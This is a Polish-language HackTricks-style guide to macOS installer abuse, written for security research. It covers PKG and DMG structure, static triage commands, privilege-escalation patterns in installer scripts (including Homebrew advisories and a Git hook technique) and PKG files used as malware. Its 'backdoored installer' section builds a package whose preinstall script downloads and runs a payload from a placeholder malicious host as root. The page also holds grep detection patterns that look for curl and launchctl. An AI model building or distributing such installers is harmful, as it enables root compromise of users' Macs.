# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Nadużycia związane z instalatorami macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Podstawowe informacje o pakietach PKG

**Pakiet instalacyjny** systemu macOS (znany również jako plik `.pkg`) to format pliku używany przez macOS do **dystrybucji oprogramowania**. Pliki te przypominają **pudełko zawierające wszystko, czego potrzebuje program** , aby poprawnie się zainstalować i działać.

Sam plik pakietu to archiwum zawierające **hierarchię plików i katalogów, które zostaną zainstalowane na komputerze docelowym** . Może także zawierać **skrypty** wykonujące zadania przed instalacją i po niej, takie jak konfigurowanie plików ustawień czy usuwanie starszych wersji oprogramowania.

### <span class="translation-source-anchor" id="package-structure"></span>Struktura pakietu

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (XML)**: dostosowania (tytuł, tekst powitalny…) oraz skrypty i kontrole instalacji
- **PackageInfo (XML)**: informacje, wymagania instalacyjne, lokalizacja instalacji, ścieżki do uruchamianych skryptów
- **Bill of materials (BOM)**: lista plików do zainstalowania, zaktualizowania lub usunięcia wraz z uprawnieniami do plików
- **Payload (archiwum CPIO skompresowane gzipem)**: pliki do zainstalowania w lokalizacji `install-location` określonej w PackageInfo
- **Scripts (archiwum CPIO skompresowane gzipem)**: skrypty uruchamiane przed instalacją i po niej oraz dodatkowe zasoby, rozpakowywane do katalogu tymczasowego w celu wykonania.

### <span class="translation-source-anchor" id="decompress"></span>Dekompresja

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Aby wyświetlić zawartość instalatora bez ręcznego rozpakowywania go, możesz również skorzystać z bezpłatnego narzędzia [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Skróty do wstępnej analizy statycznej

Jeśli celem jest analiza, spróbuj **najpierw nie otwierać pakietu za pomocą `Installer.app`**. Niektóre pakiety mogą wykonywać kod natychmiast po otwarciu ich w Installerze (na przykład za pomocą `system.run()` lub wtyczek instalatora), dlatego bezpieczniej jest zwykle zacząć od wyodrębnienia zawartości w trybie offline.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Podstawowe informacje o plikach DMG

Pliki DMG, czyli obrazy dysków Apple, to format plików używany przez system macOS firmy Apple do tworzenia obrazów dysków. Plik DMG to w zasadzie **obraz dysku, który można zamontować** (zawiera własny system plików) i który przechowuje surowe dane blokowe, zazwyczaj skompresowane, a czasem zaszyfrowane. Po otwarciu pliku DMG system macOS **montuje go tak, jakby był fizycznym dyskiem**, umożliwiając dostęp do jego zawartości.

> [!CAUTION]
> Pamiętaj, że instalatory **`.dmg`** obsługują **tak wiele formatów** , że w przeszłości wykorzystywano niektóre z nich zawierające luki do uzyskania **wykonywania kodu w jądrze**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Struktura obrazu dysku

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Hierarchia plików DMG może się różnić w zależności od zawartości. Obrazy DMG aplikacji mają jednak zazwyczaj następującą strukturę:

- Poziom główny: główny katalog obrazu dysku. Często zawiera aplikację i ewentualnie łącze do folderu Aplikacje.
  - Aplikacja (.app): właściwa aplikacja. W systemie macOS aplikacja jest zwykle pakietem zawierającym wiele pojedynczych plików i folderów, które składają się na aplikację.
  - Łącze do folderu Aplikacje: skrót do folderu Aplikacje w systemie macOS. Ułatwia on instalację aplikacji. Aby ją zainstalować, możesz przeciągnąć plik .app na ten skrót.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Podniesienie uprawnień przez nadużycie pakietu

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Wykonywanie z katalogów publicznych

Jeśli skrypt instalacyjny lub deinstalacyjny wykonuje plik, taki jak **`/var/tmp/Installerutil`** , a osoba atakująca może go podmienić, może podnieść uprawnienia, gdy instalator go uruchomi. Przytoczone prelekcje i instrukcje pokazują różne warianty tego niebezpiecznego wzorca skryptu zewnętrznego.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

To [funkcja publiczna](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg), której różne instalatory i programy aktualizujące używają do **uruchamiania czegoś z uprawnieniami roota**. Funkcja ta przyjmuje jako parametr **ścieżkę** do **pliku** do **uruchomienia** , jednak jeśli osoba atakująca mogłaby **zmodyfikować** ten plik, mogłaby **nadużyć** jego uruchomienia z uprawnieniami roota, aby **podnieść uprawnienia**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Więcej informacji w tej prelekcji: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Nadużywanie środowiska i shebanga

Współczesne błędy w PackageKit pokazały, że skrypty instalacyjne często są uruchamiane jako **zaufany kod roota** , a jednocześnie w pobliżu pozostaje kontekst kontrolowany przez osobę atakującą. Podczas audytowania pakietów dostawców zwróć szczególną uwagę na:

- Interpretery powłoki, takie jak `#!/bin/zsh` / `#!/bin/bash`
- Wywołania takie jak `sudo -u $USER`, `launchctl asuser` lub dowolną logikę ufającą zmiennym `$USER`, `$HOME`, `PATH`, `TMPDIR` albo ścieżkom względnym
- Interpretery inne niż powłoki, które mogą wczytywać kontrolowane przez użytkownika pliki inicjalizacyjne lub biblioteki

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Informacje o błędzie środowiska roota w PackageKit z 2024 r. (dziedziczenie `~/.zshenv` / `~/.bash*` podczas instalacji zainicjowanych przez użytkownika) znajdziesz na [ogólnej stronie o podnoszeniu uprawnień w macOS](../macos-privilege-escalation.md). Jeśli pakiet jest **podpisany przez Apple**, ten sam błąd skryptu może mieć **znaczenie dla SIP/TCC** , ponieważ `system_installd` może mieć uprawnienie `com.apple.rootless.install.heritable`; zobacz [stronę o SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Dane wejściowe utrzymujące stan i niejawne wywołania zwrotne

Nie ograniczaj przeglądu do oczywistego wstrzykiwania poleceń. Skrypt roota `preinstall`/`postinstall` może przekroczyć granicę zaufania za każdym razem, gdy wykorzystuje **stan istniejący przed instalacją**: przewidywalne pliki w `/tmp` lub `/var/tmp`, istniejący, zapisywalny przez użytkownika katalog instalacyjny, pliki konfiguracyjne, metadane repozytorium lub nazwę użytkownika przekazywaną później do `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Dwie niedawne usterki instalatora Homebrew pokazują powtarzające się warianty:

- **Własność wybrana przez osobę atakującą:** nadpisanie użytkownika pakietu odczytywano z przewidywalnego pliku `/var/tmp/.homebrew_pkg_user.plist` bez sprawdzania jego właściciela, trybu, list ACL, stanu dowiązania symbolicznego ani pochodzenia. Użytkownik z niskimi uprawnieniami mógł wskazać własne konto, a późniejszy skrypt roota `postinstall` rekursywnie przekazywał mu własność drzewa Homebrew i pamięci podręcznej. Była to luka w przypisywaniu uprawnień, a nie wstrzyknięcie poleceń powłoki.<sup>[[9]](#references)</sup>
- **Wywołania zwrotne narzędzi z istniejącego drzewa:** uruchomiony jako root skrypt `postinstall` wykonał `git checkout` w ramach instalacji, która była celowo zapisywalna dla jej zwykłego użytkownika. Umieszczenie wykonywalnego pliku `.git/hooks/post-checkout` zamieniało więc późniejszą aktualizację pakietu przez GUI/MDM w wykonanie kodu z uprawnieniami roota. Na ścieżce dla Intela scalanie dołączonego katalogu `.git` z istniejącym repozytorium zachowywało również dodane przez atakującego hooki.<sup>[[10]](#references)</sup>

Drugą prymitywę łatwo odwzorować podczas autoryzowanego testu; jej wyzwolenie następuje dopiero wtedy, gdy podatny instalator z podwyższonymi uprawnieniami uruchomi później operację Git obsługującą hooki.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Rozpakuj zagnieżdżone pakiety i przyporządkuj każde źródło kontrolowane przez atakującego do uprzywilejowanego miejsca docelowego. Oprócz bezpośredniego wykonywania kodu szukaj parserów, zmian właściciela oraz narzędzi obsługujących wtyczki lub hooki.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Aby zwiększyć bezpieczeństwo, przenieś uprzywilejowane dane wejściowe do katalogu tymczasowego należącego do roota i sprawdzaj każdą ścieżkę bezpośrednio przed użyciem (zwykły plik, oczekiwany właściciel i tryb, brak niebezpiecznych list ACL oraz brak przechodzenia przez dowiązania symboliczne). Unikaj rekursywnej zmiany właściciela z poziomu niezaufanej tożsamości. Gdy Git musi działać na istniejącym drzewie, jawnie wyłącz wywołania zwrotne (na przykład za pomocą `git -c core.hooksPath=/dev/null ...`) albo atomowo zastąp metadane repozytorium przed uruchomieniem Gita.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Wykonywanie przez montowanie

Jeśli instalator zapisuje dane w `/tmp/fixedname/bla/bla`, można **zamontować** coś w `/tmp/fixedname` z opcją noowners, aby móc **modyfikować dowolny plik podczas instalacji** i nadużyć procesu instalacji.

Przykładem jest **CVE-2021-26089** , które umożliwiło **nadpisanie skryptu uruchamianego cyklicznie** , aby uzyskać wykonanie kodu jako root. Więcej informacji w nagraniu: [**OBTS v4.0: „Mount(ain) of Bugs” — Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>Pakiety pkg jako złośliwe oprogramowanie

### <span class="translation-source-anchor" id="empty-payload"></span>Pusty ładunek

Można po prostu wygenerować plik **`.pkg`** zawierający **skrypty przed instalacją i po instalacji** , bez żadnego rzeczywistego ładunku poza złośliwym oprogramowaniem w tych skryptach.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JavaScript w pliku XML dystrybucji

Do pliku **XML dystrybucji** pakietu można dodać znaczniki **`<script>`** ; zawarty w nich kod zostanie wykonany i może **wykonywać polecenia** za pomocą **`system.run`**:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

W pakietach dystrybucyjnych zależy to zwykle od tego, czy główny plik `Distribution` zezwala na skrypty zewnętrzne, na przykład za pomocą `allow-external-scripts="true"`. Dlatego samo sprawdzenie skryptów `preinstall` / `postinstall` nie wystarczy: sam **plik XML Distribution** może zawierać hooki `installation-check` / `volume-check` oraz ścieżki bezpośredniego wykonywania `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Zmodyfikowany instalator

Złośliwy instalator wykorzystujący skrypt i kod JavaScript w pliku dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [DEF CON 27 — Rozpakowywanie pakietów: wgląd w pakiety instalacyjne macOS i typowe luki w zabezpieczeniach](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: „Dziki świat instalatorów macOS” — Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 — Rozpakowywanie pakietów: wgląd w pakiety instalacyjne macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS Red Teaming: wykorzystywanie pakietów instalacyjnych](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: eskalacja uprawnień przez macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Obejście SIP za pomocą pakietów podpisanych przez Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: „Góra błędów” — Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 — Patrick Wardle — śmierć przez tysiąc instalatorów w macOS i wszystko jest zepsute!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Instalator Homebrew dla macOS ufa kontrolowanemu przez użytkownika plikowi plist package-user](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Uruchomienie kodu z uprawnieniami roota przez hooki Git w skrypcie postinstall pakietu PKG dla macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
